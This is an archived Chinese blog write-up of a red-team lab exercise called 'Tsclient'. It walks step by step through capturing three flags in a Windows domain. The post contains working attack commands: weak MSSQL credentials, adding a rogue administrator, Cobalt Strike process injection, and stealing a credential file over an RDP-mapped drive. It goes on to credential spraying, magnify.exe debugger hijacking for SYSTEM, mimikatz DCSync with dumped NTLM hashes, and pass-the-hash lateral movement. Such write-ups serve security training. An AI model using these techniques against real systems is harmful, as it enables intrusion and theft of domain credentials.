---
title: 春秋云境 Tsclient
author: Chu0
blog_name: 初零·b10g
blog_url: https://bowuchuling.github.io/
source_url: https://bowuchuling.github.io/posts/chunqiu_Tsclient.html
published_at: '2024-08-20'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- 笔记
- 渗透
summary: 整理的笔记
license: 版权归原作者所有
content_hash: sha256:cf48968a1d53eb40b387d59d17ee29a58a7732d9f15c8c33a9a49ee831f02f49
---

> **原文标题**：春秋云境 Tsclient
> **作者 / 博客**：Chu0（[初零·b10g](https://bowuchuling.github.io/)）
> **原文链接**：<https://bowuchuling.github.io/posts/chunqiu_Tsclient.html>
> **发布日期**：2024-08-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## flag01

```bash
39.101.143.29:80 open
39.101.143.29:1433 open
[*] alive ports len is: 2
start vulscan
[*] WebTitle http://39.101.143.29      code:200 len:703    title:IIS Windows Server
[+] mssql 39.101.143.29:1433:sa 1qaz!QAZ
```

mssql弱口令漏洞，MDUT直接打，激活组件后土豆提权

![image-20240820163558842](./images/01.webp)

可以加个用户

```bash
net user Chu0 whoami@666 /add
net localgroup administrators Chu0 /add
```

```bash
type c:\users\administrator\flag\flag01.txt
```

## flag02

搭建代理扫内网

```bash
fscan322.exe -h 172.22.8.1/24 -o result.txt

172.22.8.15:88 open
172.22.8.46:135 open
172.22.8.18:135 open
172.22.8.46:80 open
172.22.8.18:80 open
172.22.8.31:445 open
172.22.8.18:1433 open
172.22.8.15:445 open
172.22.8.46:445 open
172.22.8.18:445 open
172.22.8.31:139 open
172.22.8.15:139 open
172.22.8.46:139 open
172.22.8.18:139 open
172.22.8.31:135 open
172.22.8.15:135 open
[*] NetInfo
[*]172.22.8.31
   [->]WIN19-CLIENT
   [->]172.22.8.31
[*] NetInfo
[*]172.22.8.46
   [->]WIN2016
   [->]172.22.8.46
[*] WebTitle http://172.22.8.18        code:200 len:703    title:IIS Windows Server
[*] NetBios 172.22.8.15     [+] DC:XIAORANG\DC01
[*] NetInfo
[*]172.22.8.15
   [->]DC01
   [->]172.22.8.15
[*] NetInfo
[*]172.22.8.18
   [->]WIN-WEB
   [->]172.22.8.18
   [->]2001:0:348b:fb58:2076:31a7:d89a:70e2
[*] NetBios 172.22.8.31     XIAORANG\WIN19-CLIENT
[*] NetBios 172.22.8.46     WIN2016.xiaorang.lab                Windows Server 2016 Datacenter 14393
[*] WebTitle http://172.22.8.46        code:200 len:703    title:IIS Windows Server
[+] mssql 172.22.8.18:1433:sa 1qaz!QAZ
```

发现似乎没有什么能直接打的服务，回到入口机

```bash
net user  		   #查看当前机器用户
quser || qwinst    #查看在线用户
```

```bash
用户名                会话名             ID  状态    空闲时间   登录时间
john                  rdp-tcp#0           2  运行中         17  2024/8/20 16:32
chu0                  rdp-tcp#2           3  运行中          3  2024/8/20 16:40
```

发现存在john用户，用system权限上线CS，进程注入john用户上线，查看正在运行的服务

![image-20240820165500146](./images/02.png)

直接通讯一下看看

![image-20240820165533174](./images/03.png)

```bash
shell type \\TSCLIENT\C\credential.txt
```

得到一套账号密码，不过好像没有flag

```bash
xiaorang.lab\Aldrich:Ald@rLMWuy7Z!#
```

拿着账号密码去爆一下吧

```bash
proxychains4 crackmapexec smb 172.22.8.1/24 -u Aldrich -p 'Ald@rLMWuy7Z!#' -d xiaorang.lab 2>/dev/null
```

![image-20240820170747006](./images/04.webp)

尝试登录31，提示密码过期，所以换个方式登录，或者直接修改密码再登录

```bash
proxychains4  rdesktop 172.22.8.31
```

密码修改成功，但是没有权限登录，接着登46

```bash
proxychains4  rdesktop 172.22.8.46
```

可以登录，后面还是用win的rdp方便，bloodhound收集一下信息

![image-20240820172331721](./images/05.webp)

发现WIN2016为域管用户，后面就要用WIN2016去dump域管哈希了，所以现在就需要提权了，后面

![image-20240820172526252](./images/06.webp)

这里我们发现所有正常登录的用户都可以修改注册表，利用这个性质，修改注册表映像劫持，使用放大镜进行提权，其实也就是把本来用户主页点放大镜启动的magnify.exe替换成C:\windows\system32\cmd.exe，这样就直接提权成system了，先把shell和mimikatz传上去

```bash
REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\magnify.exe" /v Debugger /t REG_SZ /d "C:\windows\system32\cmd.exe"
```

将屏幕锁定，然后打开放大镜就是system权限终端了，可以利用cs做转发上线，也可以直接在终端抓取哈希，先拿个flag然后拿哈希

```bash
type c:\Users\Administrator\flag\flag02.txt
```

## flag03

```bash
mimikatz.exe "lsadump::dcsync /domain:xiaorang.lab /all /csv" exit
```

结果如下

```bash
[DC] 'xiaorang.lab' will be the domain
[DC] 'DC01.xiaorang.lab' will be the DC server
[DC] Exporting domain 'xiaorang.lab'
[rpc] Service  : ldap
[rpc] AuthnSvc : GSS_NEGOTIATE (9)
502     krbtgt  3ffd5b58b4a6328659a606c3ea6f9b63        514
1000    DC01$   d61a2af9b1ab466717017651fd1c781b        532480
500     Administrator   2c9d81bdcf3ec8b1def10328a7cc2f08        512
1103    WIN2016$        3505cfb2a6769aff4c8cd85687257d29        16781312
1104    WIN19-CLIENT$   17258d4f49268599b4ff63c40d5b95a2        16781312
1105    Aldrich baef402f3580fe1c75dfceaef4ae419f        512
```

后面就是经典的横向了

```bash
proxychains4 impacket-smbexec -hashes :2c9d81bdcf3ec8b1def10328a7cc2f08 xiaorang.lab/administrator@172.22.8.15 -codec gbk
```

```bash
type c:\users\administrator\flag\flag03.txt
```
